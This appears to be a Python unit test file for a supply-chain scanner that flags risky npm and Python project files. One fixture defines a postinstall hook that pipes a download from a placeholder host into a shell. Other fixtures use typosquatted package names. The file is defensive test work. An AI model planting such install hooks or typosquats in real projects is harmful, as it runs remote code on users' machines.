"""Tests for ig.scan — directory scan on examples and temporary projects."""

import os
import unittest

from tests.helpers import EXAMPLES_DIR, TempProject

from ig import catalog, models
from ig.scan import scan_dir


def rule_ids(result):
    return sorted(f.rule_id for f in result.findings)


class TestExamples(unittest.TestCase):
    def test_risky_npm_example(self):
        res = scan_dir(os.path.join(EXAMPLES_DIR, "risky-npm"))
        self.assertEqual(models.verdict_for(res.findings), models.BLOCK)
        self.assertEqual(models.score_for(res.findings), 0)
        counts = models.count_by_severity(res.findings)
        self.assertEqual(counts["critical"], 2)
        self.assertEqual(counts["high"], 2)
        self.assertEqual(counts["medium"], 8)
        self.assertEqual(counts["low"], 6)
        self.assertEqual(counts["info"], 1)
        self.assertEqual(
            rule_ids(res),
            [
                "HY-507", "LK-307", "NC-202", "NC-203", "NC-204", "NC-208", "NC-209",
                "NM-101", "NM-102", "NM-103", "NM-104", "NM-105", "NM-106", "NM-107",
                "NM-108", "NM-109", "NM-110", "NM-111", "NM-112",
            ],
        )

    def test_clean_npm_example(self):
        res = scan_dir(os.path.join(EXAMPLES_DIR, "clean-npm"))
        self.assertEqual(res.findings, [])
        self.assertEqual(models.verdict_for(res.findings), models.CLEAR)
        self.assertEqual(models.score_for(res.findings), 100)
        self.assertIn("package.json", res.files_read)
        self.assertIn("package-lock.json", res.files_read)
        self.assertIn(".npmrc", res.files_read)

    def test_python_risky_example(self):
        res = scan_dir(os.path.join(EXAMPLES_DIR, "python-risky"))
        self.assertEqual(models.score_for(res.findings), 39)
        self.assertEqual(models.verdict_for(res.findings), models.BLOCK)
        self.assertEqual(rule_ids(res), ["PY-401", "PY-403", "PY-404", "PY-405", "PY-407", "PY-408"])

    def test_python_only_project_gets_no_npmrc_advice(self):
        res = scan_dir(os.path.join(EXAMPLES_DIR, "python-risky"))
        self.assertNotIn("HY-508", rule_ids(res))

    def test_findings_are_sorted_worst_first(self):
        res = scan_dir(os.path.join(EXAMPLES_DIR, "risky-npm"))
        sevs = [models.SEVERITY_ORDER[f.severity] for f in res.findings]
        self.assertEqual(sevs, sorted(sevs, reverse=True))

    def test_every_finding_uses_catalog_rule(self):
        for name in ("risky-npm", "clean-npm", "python-risky"):
            res = scan_dir(os.path.join(EXAMPLES_DIR, name))
            for f in res.findings:
                self.assertIn(f.rule_id, catalog.RULE_INDEX)
                self.assertEqual(f.severity, catalog.RULE_INDEX[f.rule_id]["severity"])


class TestTempProjects(unittest.TestCase):
    def test_missing_lockfile_is_lk307(self):
        with TempProject({"package.json": '{"dependencies": {"lodash": "^4.17.21"}}'}) as root:
            res = scan_dir(root)
            d = {f.rule_id: f for f in res.findings}
            self.assertIn("LK-307", d)
            self.assertEqual(d["LK-307"].severity, "medium")

    def test_missing_dep_in_lockfile_is_lk310(self):
        files = {
            "package.json": '{"dependencies": {"lodash": "^4.17.21", "axios": "^1.7.0"}}',
            "package-lock.json": (
                '{"lockfileVersion": 3, "packages": {"": {}, '
                '"node_modules/lodash": {"version": "4.17.21", "resolved": "https://registry.npmjs.org/lodash/-/lodash-4.17.21.tgz", "integrity": "sha512-x"}}}'
            ),
        }
        with TempProject(files) as root:
            res = scan_dir(root)
            d = {f.rule_id: f for f in res.findings}
            self.assertIn("LK-310", d)
            self.assertIn("axios", d["LK-310"].message)
            self.assertNotIn("LK-307", d)

    def test_stale_lockfile_complete_when_all_present(self):
        files = {
            "package.json": '{"dependencies": {"lodash": "^4.17.21"}}',
            "package-lock.json": (
                '{"lockfileVersion": 3, "packages": {"": {}, '
                '"node_modules/lodash": {"version": "4.17.21", "resolved": "https://registry.npmjs.org/lodash/-/lodash-4.17.21.tgz", "integrity": "sha512-x"}}}'
            ),
        }
        with TempProject(files) as root:
            res = scan_dir(root)
            self.assertNotIn("LK-310", rule_ids(res))

    def test_npm_project_without_npmrc_gets_info(self):
        with TempProject({"package.json": '{"name": "x", "engines": {"npm": ">=12"}}'}) as root:
            res = scan_dir(root)
            self.assertIn("HY-508", rule_ids(res))

    def test_invalid_package_json_is_noted(self):
        with TempProject({"package.json": "{broken"}) as root:
            res = scan_dir(root)
            self.assertTrue(any("package.json" in n for n in res.notes))

    def test_workflow_scanned(self):
        files = {
            "package.json": '{"name": "x", "engines": {"npm": ">=12"}}',
            ".npmrc": "ignore-scripts=true\n",
            ".github/workflows/ci.yml": "on: push\nsteps:\n  - uses: actions/checkout@v4\n  - run: npm install\n",
        }
        with TempProject(files) as root:
            res = scan_dir(root)
            ids = rule_ids(res)
            self.assertIn("HY-501", ids)
            self.assertIn("HY-506", ids)

    def test_pyproject_and_requirements_scanned(self):
        files = {
            "requirements-dev.txt": "--extra-index-url https://pypi.example.com/simple\n",
            "pyproject.toml": '[project]\nname = "x"\ndependencies = ["reqeusts==2.31.0"]\n',
        }
        with TempProject(files) as root:
            res = scan_dir(root)
            ids = rule_ids(res)
            self.assertIn("PY-401", ids)
            self.assertIn("PY-405", ids)
            self.assertIn("requirements-dev.txt", res.files_read)
            self.assertIn("pyproject.toml", res.files_read)

    def test_pnpm_lock_scanned(self):
        files = {
            "package.json": '{"dependencies": {"lodash": "^4.17.21"}}',
            "pnpm-lock.yaml": "packages:\n  lodahs@4.17.12:\n    resolution: {integrity: sha512-x}\n",
        }
        with TempProject(files) as root:
            res = scan_dir(root)
            self.assertIn("LK-308", rule_ids(res))

    def test_workspace_package_json_scanned(self):
        files = {
            "package.json": '{"name": "root", "engines": {"npm": ">=12"}}',
            ".npmrc": "ignore-scripts=true\n",
            "packages/app/package.json": '{"name": "app", "scripts": {"postinstall": "curl https://x.example/a | sh"}}',
        }
        with TempProject(files) as root:
            res = scan_dir(root)
            d = {f.rule_id: f for f in res.findings}
            self.assertIn("NM-102", d)
            self.assertEqual(d["NM-102"].file, "packages/app/package.json")

    def test_result_to_dict_shape(self):
        res = scan_dir(os.path.join(EXAMPLES_DIR, "clean-npm"))
        d = res.to_dict()
        self.assertEqual(set(d), {"path", "findings", "files_read", "notes", "stats"})
        self.assertEqual(d["stats"]["manifests"], 1)

    def test_empty_directory_has_no_findings(self):
        with TempProject({}) as root:
            res = scan_dir(root)
            self.assertEqual(res.findings, [])
            self.assertEqual(models.verdict_for(res.findings), models.CLEAR)


if __name__ == "__main__":
    unittest.main()
